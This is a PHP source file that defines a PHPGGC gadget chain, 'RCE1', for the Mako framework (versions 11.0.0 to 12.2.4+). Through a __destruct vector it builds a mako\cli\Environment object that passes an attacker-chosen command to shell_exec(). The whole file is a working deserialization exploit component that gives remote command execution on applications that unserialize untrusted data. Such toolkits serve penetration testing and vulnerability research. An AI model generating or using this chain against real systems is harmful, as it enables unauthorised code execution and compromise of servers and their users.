<?php

namespace GadgetChain\Mako;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '11.0.0 <= 12.2.4+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \mako\cli\Environment($parameters['command']);
    }
}
